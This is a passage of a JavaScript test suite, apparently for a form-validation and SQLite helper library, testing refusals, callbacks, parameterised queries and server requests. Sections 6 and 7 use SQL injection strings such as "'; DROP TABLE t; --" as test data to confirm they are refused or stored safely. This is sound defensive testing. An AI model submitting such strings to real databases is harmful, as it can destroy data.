            { rule: 'min', value: 2, counts: 'characters', column: 'Leads.name' }, { rule: 'max', value: 60, counts: 'characters', column: 'Leads.name' },
            { rule: 'min', value: 3, counts: 'characters', column: 'Contacts.name' }, { rule: 'max', value: 50, counts: 'characters', column: 'Contacts.name' },
          ],
        },
        { field: 'note', type: 'text', required: false, rules: [] },
      ],
    },
  }
  fs.writeFileSync(pairPath, JSON.stringify(pair, null, 2) + '\n')
  step('load another file of rules', { do: 'load', path: pairPath }, { value: null })
  step('arrived: a field that reaches two columns is refused by both minimums, each with its column',
    { do: 'arrived', shape: 'Pair', values: { name: 'a', note: 'anything' } },
    refusedAnswer([{ field: 'name', rule: 'min', value: 2, column: 'Leads.name' }, { field: 'name', rule: 'min', value: 3, column: 'Contacts.name' }]))
  step('arrived: only the larger minimum fails', { do: 'arrived', shape: 'Pair', values: { name: 'ab' } },
    refusedAnswer([{ field: 'name', rule: 'min', value: 3, column: 'Contacts.name' }]))
  step('arrived: a field that reaches no column is only checked by its type', { do: 'arrived', shape: 'Pair', values: { name: 'abc', note: '' } }, { value: { name: 'abc', note: null } })
  step('arrived: the shape of the first file is no longer in the file, so it is an error and no pass', { do: 'arrived', shape: 'Lead', values: { name: '' } }, errorNaming('Lead'))

  const results = python(steps.map((s) => s.operation))
  const cases = steps.map((s, i) => Object.assign({ title: s.label }, s, { result: results[i] }))
  each('every step gives what section 8 of the design says', cases, (c) => (typeof c.expected === 'function' ? c.expected(c.result) : differs(c.result, c.expected)))

  // the file of rules is read from the folder of rules.py the first time it is needed
  const defaultApi = path.join(tmp, 'default-api')
  fs.mkdirSync(path.join(defaultApi, 'kavana'), { recursive: true })
  for (const name of ['rules.py', 'db.py']) fs.copyFileSync(path.join(apiFolder, 'kavana', name), path.join(defaultApi, 'kavana', name))
  fs.copyFileSync(samplePath, path.join(defaultApi, 'kavana', 'rules.json'))
  const byDefault = python([{ do: 'arrived', shape: 'Lead', values: good }, { do: 'arrived', shape: 'Lead', values: { name: 'a', email: 'dana@example.com' } }], { api: defaultApi })
  expect(same(byDefault[0], noCode) && same(byDefault[1], noCode),
    'rules.py reads rules.json from its own folder when load is not called (the column in the error comes from that file)', shown(byDefault))
})

// ================================================================ 6. sendForm
await section('6. sendForm, with a made-up ask', async () => {
  if (!browser) { fail('sendForm cannot run', 'rules.ts did not load'); return }
  const answer = (status, body) => new Response(body === undefined ? null : JSON.stringify(body), { status, headers: { 'Content-Type': 'application/json' } })
  const good = { name: 'Dana', email: 'dana@example.com', message: '' }
  const callbacks = ['emailTheOwner', 'saveTheLead']
  const refusal = { field: 'name', rule: 'words', column: 'Leads.name' }
  // an ask that answers by the name of the function, and keeps a list of what it was asked
  const asking = (answers) => {
    const calls = []
    const ask = async (name, values) => {
      calls.push([name, values])
      const reply = answers[name]
      if (reply instanceof Error) throw reply
      return reply ? reply() : answer(200, {})
    }
    return { ask, calls }
  }
  const run = async (answers, values, list) => {
    const { ask, calls } = asking(answers)
    const forms = browser.formsOver(sample, ask)
    const result = await forms.sendForm(forms.shapeOf('Lead'), values || good, list || callbacks)
    return { result, calls }
  }

  {
    const { ask, calls } = asking({})
    const forms = browser.formsOver(sample, ask)
    const bad = { name: 'a', email: 'nope', message: '' }
    const result = await forms.sendForm(forms.shapeOf('Lead'), bad, callbacks)
    expect(same(result, { sent: false, refused: [{ field: 'name', rule: 'min', value: 2, column: 'Leads.name' }, { field: 'email', rule: 'email', column: 'Leads.email' }] }) && calls.length === 0,
      'a field that fails sends nothing and gives the refusals of the form', shown(result) + ' after ' + calls.length + ' request(s)')
    expect(same(forms.checkForm(forms.shapeOf('Lead'), bad), result.refused), 'checkForm gives the same refusals, each with its field', shown(forms.checkForm(forms.shapeOf('Lead'), bad)))
    expect(same(forms.checkForm(forms.shapeOf('Lead'), good), []), 'checkForm gives nothing for a good form, and an empty optional message passes')
    expect(same(forms.checkForm(forms.shapeOf('Lead'), {}).map((r) => r.field + ':' + r.rule), ['name:required', 'email:required']), 'checkForm gives required for every field that is left out')
    let thrown = null
    try { forms.shapeOf('Nobody') } catch (error) { thrown = error }
    expect(thrown instanceof Error && thrown.message.includes('Nobody'), 'shapeOf throws an error that names the shape when the file of rules does not hold it', shown(thrown && thrown.message))
    expect(same(forms.shapeOf('Lead').map((f) => f.field), ['name', 'email', 'message']), 'shapeOf gives the fields of the shape in their order')
    let inherited = null
    try { forms.shapeOf('constructor') } catch (error) { inherited = error }
    expect(inherited instanceof Error, 'shapeOf does not take a name that only the language has, such as constructor')
  }
  {
    const { result, calls } = await run({})
    expect(same(result, { sent: true }) && same(calls, [['emailTheOwner', { lead: good }], ['saveTheLead', { lead: good }]]),
      'all answers good gives sent: true, and every callback got the form under the name of its parameter', shown(result) + ' ' + shown(calls))
  }
  {
    const { ask, calls } = asking({})
    const forms = browser.formsOver(sample, ask)
    let thrown = null
    try { await forms.sendForm(forms.shapeOf('Lead'), good, ['emailTheOwner', 'ghost']) } catch (error) { thrown = error }
    expect(thrown instanceof Error && thrown.message.includes('ghost') && calls.length === 0,
      'a callback that the file of rules does not hold is an error that names it, and nothing is sent', shown(thrown && thrown.message) + ' after ' + calls.length + ' request(s)')
    let inherited = null
    try { await forms.sendForm(forms.shapeOf('Lead'), good, ['constructor']) } catch (error) { inherited = error }
    expect(inherited instanceof Error && calls.length === 0, 'a callback is not found among the names that only the language has, such as constructor')
  }
  {
    const { ask, calls } = asking({})
    const other = Object.assign({}, sample, { callbacks: { saveTheLead: 'form' } })
    const forms = browser.formsOver(other, ask)
    const result = await forms.sendForm(forms.shapeOf('Lead'), good, ['saveTheLead'])
    expect(same(result, { sent: true }) && same(calls, [['saveTheLead', { form: good }]]), 'the parameter is the one that the file of rules gives for that callback', shown(calls))
  }
  {
    const { result } = await run({ saveTheLead: () => answer(422, { refused: [refusal] }) })
    expect(same(result, { sent: false, refused: [refusal] }), 'an answer with status 422 and a body of refusals gives the refusals of the server', shown(result))
  }
  {
    const stray = { field: 'body', rule: 'scan', column: 'Notes.body' }
    const { result } = await run({ saveTheLead: () => answer(422, { refused: [stray] }) })
    expect(same(result, { sent: false, refused: [] }), 'a refusal of a field that the form does not have is left out, so the form says that it could not be sent', shown(result))
    const { result: mixed } = await run({ saveTheLead: () => answer(422, { refused: [stray, refusal] }) })
    expect(same(mixed, { sent: false, refused: [refusal] }), 'beside a refusal of its own field, the form gives that one', shown(mixed))
  }
  {
    // the refusal of a scan comes from the server, as the refusal of a rule in words does: the form gives it as it came, and it holds no other word of it
    const scanRefusal = { field: 'name', rule: 'scan', column: 'Leads.name' }
    const { result } = await run({ saveTheLead: () => answer(422, { refused: [scanRefusal] }) })
    expect(same(result, { sent: false, refused: [scanRefusal] }), 'an answer with status 422 that refuses a field for its scan gives that refusal, as it does for a rule in words', shown(result))
    const { result: together } = await run({ emailTheOwner: () => answer(422, { refused: [scanRefusal] }), saveTheLead: () => answer(422, { refused: [scanRefusal, refusal, { field: 'message', rule: 'scan', column: 'Leads.message' }] }) })
    expect(same(together, { sent: false, refused: [scanRefusal, refusal, { field: 'message', rule: 'scan', column: 'Leads.message' }] }),
      'the refusals for the scan and for the rule in words of two callbacks are given together, each once, in the order of the callbacks', shown(together))
  }
  {
    // the browser holds no scan: a form that the patterns of the columns let through is sent, though the server refuses it for its scan
    const { ask, calls } = asking({})
    const forms = browser.formsOver(sample, ask)
    const attack = { name: "x'--", email: 'dana@example.com', message: "x'; DROP TABLE Leads; --" }
    const result = await forms.sendForm(forms.shapeOf('Lead'), attack, callbacks)
    expect(same(forms.checkForm(forms.shapeOf('Lead'), attack), []) && same(result, { sent: true }) && calls.length === 2,
      'the browser holds no scan: checkForm gives no refusal for a form that holds an attempt that the patterns of its columns let through, and sendForm sends it', shown(result) + ' ' + shown(forms.checkForm(forms.shapeOf('Lead'), attack)) + ' after ' + calls.length + ' request(s)')
    const onServer = python([{ do: 'load', path: samplePath }, { do: 'in_words', key: 'Leads.name', function: 'allow_all' }, { do: 'arrived', shape: 'Lead', values: attack }])[2]
    expect(same(onServer, refusedAnswer([{ field: 'name', rule: 'scan', column: 'Leads.name' }, { field: 'message', rule: 'scan', column: 'Leads.message' }])),
      'and the server refuses that same form for its scan', shown(onServer))
  }
  {
    const { result } = await run({ saveTheLead: () => answer(500, { error: 'it broke' }) })
    expect(same(result, { sent: false, refused: [] }), 'another failed answer gives sent: false and no refusals', shown(result))
  }
  {
    const { result } = await run({ saveTheLead: () => answer(422, { problem: 'no list' }) })
    expect(same(result, { sent: false, refused: [] }), 'a 422 answer whose body has no refusals gives no refusals', shown(result))
  }
  {
    const { result } = await run({ saveTheLead: () => new Response('this is not json', { status: 422 }) })
    expect(same(result, { sent: false, refused: [] }), 'a 422 answer whose body is not json gives no refusals', shown(result))
  }
  {
    const { result } = await run({ saveTheLead: () => answer(400, { refused: [refusal] }) })
    expect(same(result, { sent: false, refused: [] }), 'only the status 422 carries refusals', shown(result))
  }
  {
    const { result } = await run({ saveTheLead: new Error('offline') })
    expect(same(result, { sent: false, refused: [] }), 'a request that cannot be made gives sent: false and no refusals', shown(result))
  }
  {
    // a field that may stay empty is checked when it holds a value: the form refuses it, and nothing is sent
    const { ask, calls } = asking({})
    const forms = browser.formsOver(sample, ask)
    const result = await forms.sendForm(forms.shapeOf('Lead'), { name: 'Dana', email: 'dana@example.com', message: 'x'.repeat(2001) }, callbacks)
    expect(same(result, { sent: false, refused: [{ field: 'message', rule: 'max', value: 2000, column: 'Leads.message' }] }) && calls.length === 0,
      'a field that may stay empty and holds a bad value is refused by the form before anything is sent', shown(result) + ' after ' + calls.length + ' request(s)')
  }
  for (const body of [{ refused: 'a text' }, { refused: null }, { refused: {} }, { refused: { 0: refusal } }, { refused: 5 }]) {
    const { result } = await run({ saveTheLead: () => answer(422, body) })
    expect(same(result, { sent: false, refused: [] }), 'a 422 answer whose refused is not a list counts as a failed answer: ' + shown(body), shown(result))
  }
  for (const status of [300, 301, 302, 304, 307, 399]) {
    const { result } = await run({ saveTheLead: () => answer(status) })
    expect(same(result, { sent: false, refused: [] }), 'an answer with the status ' + status + ' counts as a failed answer', shown(result))
  }
  {
    // a request that throws at once, before it gives back anything: a failed answer, and the other callbacks still run
    const calls = []
    const ask = (name, values) => {
      calls.push([name, values])
      if (name === 'emailTheOwner') throw new Error('thrown at once')
      return Promise.resolve(answer(200, {}))
    }
    const forms = browser.formsOver(sample, ask)
    const result = await forms.sendForm(forms.shapeOf('Lead'), good, callbacks)
    expect(same(result, { sent: false, refused: [] }) && same(calls.map((call) => call[0]), ['emailTheOwner', 'saveTheLead']),
      'a request that throws at once counts as a failed answer, and the other callbacks still run', shown(result) + ' ' + shown(calls.map((call) => call[0])))
  }
  {
    // an ask that gives back nothing (undefined) is a failed answer, the same as one that gives back null: no error, and the other callbacks still run.
    // The three ways are an ask that is a function with no answer at once, one that answers after a wait, and one that answers null.
    const NOTHING = [
      ['gives back undefined at once, with no promise', () => undefined],
      ['gives back a promise of undefined', () => Promise.resolve(undefined)],
      ['gives back a promise of null', () => Promise.resolve(null)],
    ]
    for (const [what, reply] of NOTHING) {
      for (const [where, nothingFor] of [['the first callback', 'emailTheOwner'], ['the last callback', 'saveTheLead']]) {
        const calls = []
        const ask = (name, values) => { calls.push(name); return name === nothingFor ? reply() : Promise.resolve(answer(200, {})) }
        const forms = browser.formsOver(sample, ask)
        let result = null
        let thrown = null
        try { result = await forms.sendForm(forms.shapeOf('Lead'), good, callbacks) } catch (error) { thrown = error }
        expect(thrown === null && same(result, { sent: false, refused: [] }) && same(calls, ['emailTheOwner', 'saveTheLead']),
          'an ask that ' + what + ' for ' + where + ' counts as a failed answer, and the other callback still runs',
          thrown ? 'it threw ' + shown(String(thrown)) : shown(result) + ' ' + shown(calls))
      }
    }
    // the refusals of another callback are still reported next to a callback that gave nothing
    for (const [what, reply] of NOTHING) {
      const ask = (name) => (name === 'emailTheOwner' ? reply() : Promise.resolve(answer(422, { refused: [refusal] })))
      const forms = browser.formsOver(sample, ask)
      let result = null
      let thrown = null
      try { result = await forms.sendForm(forms.shapeOf('Lead'), good, callbacks) } catch (error) { thrown = error }
      expect(thrown === null && same(result, { sent: false, refused: [refusal] }),
        'an ask that ' + what + ' for one callback, and a 422 answer for the other: the refusals are still given', thrown ? 'it threw ' + shown(String(thrown)) : shown(result))
    }
  }
  {
    // the same, with the callback that throws in the middle of the list, and a refusal from one that runs after it
    const calls = []
    const ask = (name, values) => {
      calls.push(name)
      if (name === 'b') throw new Error('thrown at once')
      return Promise.resolve(name === 'c' ? answer(422, { refused: [refusal] }) : answer(200, {}))
    }
    const three = Object.assign({}, sample, { callbacks: { a: 'one', b: 'two', c: 'three' } })
    const forms = browser.formsOver(three, ask)
    const result = await forms.sendForm(forms.shapeOf('Lead'), good, ['a', 'b', 'c'])
    expect(same(result, { sent: false, refused: [refusal] }) && same(calls, ['a', 'b', 'c']),
      'a request that throws at once does not hide the refusals of the callbacks after it', shown(result) + ' ' + shown(calls))
  }
  {
    const { result } = await run({ emailTheOwner: () => answer(500, {}), saveTheLead: () => answer(422, { refused: [refusal] }) })
    expect(same(result, { sent: false, refused: [refusal] }), 'a failed answer and an answer of refusals together give the refusals', shown(result))
  }
  {
    const other = { field: 'email', rule: 'words', column: 'Leads.email' }
    const { result } = await run({ emailTheOwner: () => answer(422, { refused: [refusal] }), saveTheLead: () => answer(422, { refused: [refusal, other] }) })
    expect(same(result, { sent: false, refused: [refusal, other] }), 'the same refusal from two callbacks is given once, in the order of the callbacks', shown(result))
  }
  {
    // every answer comes after a pause, so what was started can be looked at before any answer is there
    const started = []
    const ask = (name, values) => { started.push([name, values]); return new Promise((resolve) => setTimeout(() => resolve(answer(204)), 5)) }
    const three = Object.assign({}, sample, { callbacks: { a: 'one', b: 'two', c: 'three' } })
    const forms = browser.formsOver(three, ask)
    const sending = forms.sendForm(forms.shapeOf('Lead'), good, ['a', 'b', 'c'])
    expect(same(started, [['a', { one: good }], ['b', { two: good }], ['c', { three: good }]]), 'the callbacks are all started before any is awaited', 'started: ' + shown(started))
    const result = await sending
    expect(same(result, { sent: true }), 'and when all are done it gives sent: true', shown(result))
  }
  {
    // forms.ts is the few lines that join the three files: it must give the same functions, over the real askFunction
    const jsonUrl = pathToFileURL(samplePath).href
    const hooks = registerHooks({
      resolve(specifier, context, nextResolve) {
        if (specifier === './rules.json') return { url: jsonUrl, shortCircuit: true }
        if (/^\.\.?\//.test(specifier) && !/\.[a-z]+$/.test(specifier)) return nextResolve(specifier + '.ts', context)
        return nextResolve(specifier, context)
      },
      load(url, context, nextLoad) {
        if (url === jsonUrl) return { format: 'module', source: 'export default ' + fs.readFileSync(samplePath, 'utf8'), shortCircuit: true }
        return nextLoad(url, context)
      },
    })
    let forms = null
    try { forms = await load(path.join(webFolder, 'forms.ts')) } finally { hooks.deregister() }
    if (forms) {
      const seen = []
      const real = globalThis.fetch
      globalThis.fetch = async (url, init) => { seen.push([url, init.method, init.body]); return answer(204) }
      try {
        const result = await forms.sendForm(forms.shapeOf('Lead'), good, callbacks)
        expect(same(Object.keys(forms).sort(), ['checkForm', 'sendForm', 'shapeOf']) && same(result, { sent: true })
          && same(seen.map((s) => s[0]), ['/api/functions/emailTheOwner', '/api/functions/saveTheLead']) && seen.every((s) => s[1] === 'POST' && s[2] === JSON.stringify({ lead: good })),
        'forms.ts gives shapeOf, checkForm and sendForm, and sendForm sends through askFunction', shown(seen) + ' ' + shown(Object.keys(forms)))
      } finally { globalThis.fetch = real }
    }
  }
})

// ================================================================ 7. db
await section('7. db: a value is always a parameter', async () => {
  const attack = "'; DROP TABLE t; --"
  const columns = ['"id" INTEGER PRIMARY KEY', '"c" TEXT']
  const operations = [
    { do: 'spy_on' },
    { do: 'table', name: 't', columns },
    { do: 'create_all' },
    { do: 'create_all' },
    { do: 'run', sql: 'INSERT INTO "t" ("c") VALUES (?)', values: [attack] },
    { do: 'run', sql: 'INSERT INTO "t" ("c") VALUES (?)', values: ["O'Brien"] },
    { do: 'rows', sql: 'SELECT "c" FROM "t" WHERE "c" = ?', values: [attack] },
    { do: 'rows', sql: 'SELECT "id", "c" FROM "t" ORDER BY "id"', values: [] },
    { do: 'rows', sql: 'SELECT name FROM sqlite_master WHERE type = ? AND name = ?', values: ['table', 't'] },
    { do: 'rows', sql: 'SELECT sql FROM sqlite_master WHERE name = ?', values: ['t'] },
    { do: 'run', sql: 'DELETE FROM "t" WHERE "c" = ?', values: ["O'Brien"] },
    { do: 'rows', sql: 'SELECT count(*) AS n FROM "t"', values: [] },
    { do: 'spy_log' },
  ]
  const r = python(operations, { env: { KAVANA_DATABASE: ':memory:' } })
  expect(same(r[4], { value: 1 }) && same(r[5], { value: 1 }), 'run writes the rows and says how many rows it changed', shown([r[4], r[5]]))
  expect(same(r[6], { value: [{ c: attack }] }), 'a value that holds "; DROP TABLE t; --" is stored as that text, and rows finds it by it', shown(r[6]))
  expect(same(r[7], { value: [{ id: 1, c: attack }, { id: 2, c: "O'Brien" }] }), 'rows gives a list of dictionaries', shown(r[7]))
  expect(same(r[8], { value: [{ name: 't' }] }), 'the table is still there', shown(r[8]))
  const made = r[9] && r[9].value && r[9].value[0] && r[9].value[0].sql
  const inside = typeof made === 'string' ? /^CREATE TABLE "t" \((.*)\)$/s.exec(made) : null
  expect(same(r[2], { value: null }) && same(r[3], { value: null }) && inside !== null && inside[1].replace(/, /g, ',') === columns.join(','),
    'create_all makes the table from the texts of its columns, joined with a comma, and a second create_all changes nothing', shown([r[2], r[3], r[9]]))
  expect(same(r[10], { value: 1 }) && same(r[11], { value: [{ n: 1 }] }), 'a value with an apostrophe is written and deleted through parameters', shown([r[10], r[11]]))
  const log = (r[12] && r[12].value) || []
  const insert = log.find((x) => x.sql === 'INSERT INTO "t" ("c") VALUES (?)' && same(x.params, [attack]))
  const select = log.find((x) => x.sql === 'SELECT "c" FROM "t" WHERE "c" = ?' && same(x.params, [attack]))
  expect(!!insert && !!select, 'run and rows hand the text and the values apart to SQLite', shown(log.slice(-8)))
  expect(!log.some((x) => /DROP/i.test(x.sql)), 'no text that SQLite was given holds the value', shown(log.filter((x) => /DROP/i.test(x.sql))))

  // a file of its own, named by KAVANA_DATABASE, and the default file in the working folder
  const folder = path.join(tmp, 'database')
  fs.mkdirSync(folder)
  const file = path.join(folder, 'own.sqlite')
  const kept = python([
    { do: 'table', name: 'kept', columns: ['"id" INTEGER PRIMARY KEY', '"c" TEXT'] },
    { do: 'create_all' },
    { do: 'run', sql: 'INSERT INTO "kept" ("c") VALUES (?)', values: ['one'] },
    { do: 'rows', sql: 'INSERT INTO "kept" ("c") VALUES (?) RETURNING "c"', values: ['two'] },
    { do: 'close' },
    { do: 'rows', sql: 'SELECT "c" FROM "kept" ORDER BY "id"', values: [] },
    { do: 'now' },
    { do: 'close' },
    { do: 'close' },
  ], { env: { KAVANA_DATABASE: file } })
  expect(same(kept[3], { value: [{ c: 'two' }] }) && same(kept[5], { value: [{ c: 'one' }, { c: 'two' }] }) && fs.existsSync(file),
    'KAVANA_DATABASE names the file, what run and rows changed is kept after close, and close can be called again', shown(kept))
  const stamp = kept[6] && kept[6].value
  const isoForm = typeof stamp === 'string' && /^\d{4}-\d{2}-\d{2}T\d{2}:\d{2}:\d{2}(\.\d+)?(\+00:00|Z)$/.test(stamp)
  expect(isoForm && Math.abs(Date.parse(stamp) - Date.now()) < 5 * 60 * 1000, 'now gives the time now in UTC as a text in ISO form', shown(stamp))
  const working = path.join(tmp, 'working')
  fs.mkdirSync(working)
  python([{ do: 'table', name: 'x', columns: ['"c" TEXT'] }, { do: 'create_all' }, { do: 'run', sql: 'INSERT INTO "x" ("c") VALUES (?)', values: ['one'] }, { do: 'close' }],
    { cwd: working, unset: ['KAVANA_DATABASE'] })
  expect(fs.existsSync(path.join(working, 'data.sqlite')), 'with no KAVANA_DATABASE the file is data.sqlite in the working folder')
  const refused = python([
    { do: 'table', name: 'r', columns: ['"c" TEXT CHECK (length("c") >= 2)'] },
    { do: 'create_all' },
    { do: 'run', sql: 'INSERT INTO "r" ("c") VALUES (?)', values: ['a'] },
    { do: 'rows', sql: 'SELECT count(*) AS n FROM "r"', values: [] },
    { do: 'run', sql: 'INSERT INTO "r" ("c") VALUES (?)', values: ['ab'] },
    { do: 'rows', sql: 'SELECT count(*) AS n FROM "r"', values: [] },
  ], { env: { KAVANA_DATABASE: ':memory:' } })
  expect('integrity' in refused[2] && same(refused[3], { value: [{ n: 0 }] }) && same(refused[4], { value: 1 }) && same(refused[5], { value: [{ n: 1 }] }),
    'a row that a constraint refuses stays out, and the next write works', shown(refused))

  // one connection for each thread: a server answers several requests at once, each in its own thread
  const shared = path.join(folder, 'threads.sqlite')
  const threaded = python([
    { do: 'spy_on' },
    { do: 'table', name: 't', columns: ['"id" INTEGER PRIMARY KEY', '"c" TEXT'] },
    { do: 'create_all' },
    { do: 'threads', count: 4, each: 10 },
    { do: 'rows', sql: 'SELECT count(*) AS n FROM "t"', values: [] },
    { do: 'spy_connections' },
  ], { env: { KAVANA_DATABASE: shared }, timeout: 60000 })
  expect(same(threaded[3], { value: [] }) && same(threaded[4], { value: [{ n: 40 }] }),
    'four threads write ten rows each and read, with no error, and the table holds forty rows', shown(threaded.slice(2)))
  const opened = threaded[5] && threaded[5].value
  expect(Array.isArray(opened) && opened.length === 5 && new Set(opened).size === 5,
    'each thread has a connection of its own: the main thread and the four threads opened five connections, one each', shown(opened))

  // run saves what it wrote before it comes back: rows is not there to save it, and a connection that is closed keeps nothing that was not saved
  const saved = python([
    { do: 'spy_on' },
    { do: 'table', name: 's', columns: ['"c" TEXT'] },
    { do: 'create_all' },
    { do: 'run', sql: 'INSERT INTO "s" ("c") VALUES (?)', values: ['kept'] },
    { do: 'close' },
    { do: 'rows', sql: 'SELECT "c" FROM "s"', values: [] },
    { do: 'spy_connections' },
  ], { env: { KAVANA_DATABASE: path.join(folder, 'saved.sqlite') } })
  expect(same(saved[5], { value: [{ c: 'kept' }] }) && saved[6].value.length === 2,
    'a write, then close(), then a read in a new connection sees the row: run saves before it comes back (two connections were opened)', shown(saved.slice(3)))
  const closing = python([
    { do: 'table', name: 'k', columns: ['"c" TEXT'] },
    { do: 'create_all' },
    { do: 'run', sql: 'INSERT INTO "k" ("c") VALUES (?)', values: ['one'] },
    { do: 'close' },
    { do: 'close' },
    { do: 'run', sql: 'INSERT INTO "k" ("c") VALUES (?)', values: ['two'] },
    { do: 'rows', sql: 'SELECT "c" FROM "k" ORDER BY "c"', values: [] },
  ], { env: { KAVANA_DATABASE: path.join(folder, 'closing.sqlite') } })
  expect(same(closing[4], { value: null }) && same(closing[6], { value: [{ c: 'one' }, { c: 'two' }] }),
    'close can be called twice, and the next call opens a connection again', shown(closing.slice(3)))
})

// ================================================================ 8. server.ts
await section('8. server.ts: runFunction behaves as before, and askFunction is the one request', async () => {
  const mine = await load(path.join(webFolder, 'server.ts'))
  const before = fs.existsSync(templateServer) ? await load(templateServer) : null
  if (!mine) return
  if (fs.existsSync(templateServer)) {
    const old = fs.readFileSync(templateServer, 'utf8').split('\n')
    const now = fs.readFileSync(path.join(webFolder, 'server.ts'), 'utf8').split('\n')
    // the line with fetch moves into askFunction, so only the address that it builds is compared, not the whole line
    const address = "'/api/functions/' + name.split('.').map(encodeURIComponent).join('/')"
    const lines = old.filter((l) => l.includes('did not run') || l.includes('204') || l.includes('Content-Type') || l.includes('JSON.stringify'))
    const head = now.slice(0, 5)
    expect(head.every((l) => l.startsWith('//')) && head.join('\n').includes('api.ts') && !/not tried/.test(head.join('\n')) && lines.length === 4 && lines.every((l) => now.includes(l)) && old.join('\n').includes(address) && now.join('\n').includes(address),
      'server.ts has a comment at its head that names api.ts, and keeps the address, the header, the body, the error text and the 204 of the file of the template', 'a line of the file of the template is not there, or the comment at the head is another one')
  }
  const fetching = (respond) => {
    const calls = []
    const fake = async (url, init) => { calls.push({ url, init }); return respond() }
    return { calls, fake }
  }
  const observe = async (module, scenario) => {
    const { calls, fake } = fetching(scenario.respond)
    const real = globalThis.fetch
    globalThis.fetch = fake
    try {
      const value = await module.runFunction(scenario.name, scenario.values)
      return { calls, value: value === undefined ? 'undefined' : value }
    } catch (error) {
      return { calls, error: messageOf(error) }
    } finally {
      globalThis.fetch = real
    }
  }
  const json = (status, body) => () => new Response(JSON.stringify(body), { status, headers: { 'Content-Type': 'application/json' } })
  const scenarios = [
    { title: 'a function of the site, with values', name: 'lightsOn', values: { on: true }, respond: json(200, { done: true }) },
    { title: 'a function of a library: the name is split at the dot', name: 'TeamOne.tellTheBaker', values: { bread: 3 }, respond: json(200, [1, 2]) },
    { title: 'no values: the body is an empty object', name: 'lightsOn', values: undefined, respond: json(200, { ok: 1 }) },
    { title: 'status 204: undefined', name: 'lightsOff', values: {}, respond: () => new Response(null, { status: 204 }) },
    { title: 'status 201 with a body', name: 'make', values: { a: 1 }, respond: json(201, { id: 7 }) },
    { title: 'status 500: the error text', name: 'lightsOn', values: {}, respond: json(500, { error: 'x' }) },
    { title: 'status 404: the error text holds the name as it was given', name: 'A B/c.d e', values: {}, respond: json(404, {}) },
    { title: 'status 422: an answer that is not ok is an error here', name: 'saveTheLead', values: { a: 1 }, respond: json(422, { refused: [] }) },
    { title: 'a request that cannot be made', name: 'lightsOn', values: {}, respond: () => { throw new TypeError('Failed to fetch') } },
  ]
  // every scenario, against the file that the template has now and against the facts that follow
  const verdicts = []
  for (const c of scenarios) verdicts.push(Object.assign({}, c, { now: await observe(mine, c), was: before ? await observe(before, c) : null }))
  if (before) each('runFunction gives the same calls, values and errors as the file of the template that it replaces', verdicts, (c) => differs(c.now, c.was))
  else line('      (the file of the template was not found, so runFunction is only compared with the facts below)')
  const byTitle = Object.fromEntries(verdicts.map((c) => [c.title, c.now]))
  const first = byTitle['a function of the site, with values']
  expect(first.calls.length === 1 && first.calls[0].url === '/api/functions/lightsOn' && first.calls[0].init.method === 'POST'
    && same(first.calls[0].init.headers, { 'Content-Type': 'application/json' }) && first.calls[0].init.body === '{"on":true}' && same(first.value, { done: true }),
  'the address, the method, the header and the body are those of the first version', shown(first))
  expect(byTitle['a function of a library: the name is split at the dot'].calls[0].url === '/api/functions/TeamOne/tellTheBaker', 'a function of a library has the address with the library as a folder')
  expect(byTitle['no values: the body is an empty object'].calls[0].init.body === '{}', 'no values gives the body {}')
  expect(byTitle['status 204: undefined'].value === 'undefined', 'status 204 gives undefined')
  expect(byTitle['status 500: the error text'].error === 'The function lightsOn did not run: the server answered 500.', 'an answer that is not ok throws the text of the first version', shown(byTitle['status 500: the error text']))
  expect(byTitle['status 404: the error text holds the name as it was given'].calls[0].url === '/api/functions/A%20B%2Fc/d%20e'
    && byTitle['status 404: the error text holds the name as it was given'].error === 'The function A B/c.d e did not run: the server answered 404.', 'the address is encoded, and the text keeps the name as it was given')
  expect(byTitle['a request that cannot be made'].error === 'Failed to fetch', 'an error of the request goes through as it is')

  for (const module of before ? [before, mine] : [mine]) {
    const { calls, fake } = fetching(json(200, {}))
    const real = globalThis.fetch
    globalThis.fetch = fake
    let atOnce = -1
    try {
      const pending = module.runFunction('lightsOn', {})
      atOnce = calls.length
      await pending
    } finally { globalThis.fetch = real }
    expect(atOnce === 1, 'runFunction makes its request at once, before the caller awaits anything' + (module === mine ? '' : ' (the file of the template)'), 'requests at once: ' + atOnce)
  }

  for (const status of [200, 204, 422, 500]) {
    const reply = new Response(status === 204 ? null : JSON.stringify({ n: status }), { status })
    const { calls, fake } = fetching(() => reply)
    const real = globalThis.fetch
    globalThis.fetch = fake
    let given = null
    try { given = await mine.askFunction('TeamOne.tellTheBaker', { a: 1 }) } finally { globalThis.fetch = real }
    expect(given === reply && calls.length === 1 && calls[0].url === '/api/functions/TeamOne/tellTheBaker' && calls[0].init.body === '{"a":1}',
      'askFunction makes the one request and gives back the answer as it is: status ' + status)
  }
})

// ================================================================ 9. a value that is too long never reaches the pattern of its column or the scan
await section('9. a value that is too long, or is no address, never reaches the pattern of its column or the scan', async () => {
  // a text of 100000 characters, a maximum of 60 and then the pattern (a|b)*c, or the scan: every place answers with the maximum only, and at once.
  // The text of the case with the scan is one that the scan would refuse: the answer of the server shows that it was not scanned.
  const bigIndexes = vectors.values.map((c, i) => (typeof c.value === 'string' && c.value.length === 100000 && c.entry.rules.some((r) => r.rule === 'max') ? i : -1)).filter((i) => i >= 0)
  const bigRule = (c) => (c.entry.rules.some((r) => r.rule === 'scan') ? 'the scan' : 'a pattern')
  expect(bigIndexes.length >= 2 && bigIndexes.some((i) => bigRule(vectors.values[i]) === 'the scan') && bigIndexes.some((i) => bigRule(vectors.values[i]) === 'a pattern'),
    'the file of cases holds a text of 100000 characters with a maximum and a pattern, and one with a maximum and the scan', 'found ' + bigIndexes.length)
  const elapsed = (from) => Math.round(performance.now() - from)
  for (const bigIndex of bigIndexes) {
    const big = vectors.values[bigIndex]
    const what = 'the text of 100000 characters with a maximum and ' + bigRule(big)
    if (browser) {
      const from = performance.now()
      const given = names(browser.checkValue(big.entry, big.value))
      expect(same(given, ['max']) && elapsed(from) < 1000, 'the browser answers max only for ' + what + ', at once: ' + elapsed(from) + ' ms', shown(given))
    }
    if (tool) {
      const from = performance.now()
      const given = tool.ruleFailures(big.entry, big.value)
      expect(same(given, ['max']) && elapsed(from) < 1000, 'the tool answers max only for ' + what + ', at once: ' + elapsed(from) + ' ms', shown(given))
    }
    {
      const from = performance.now()
      const given = python([{ do: 'check_case', file: vectorsPath, index: bigIndex }], { timeout: 30000 })[0]
      expect(same(given, { value: [{ rule: 'max', value: 60 }] }) && elapsed(from) < 5000, 'the server answers max only for ' + what + ', at once (the start of python too): ' + elapsed(from) + ' ms', shown(given))
    }
  }

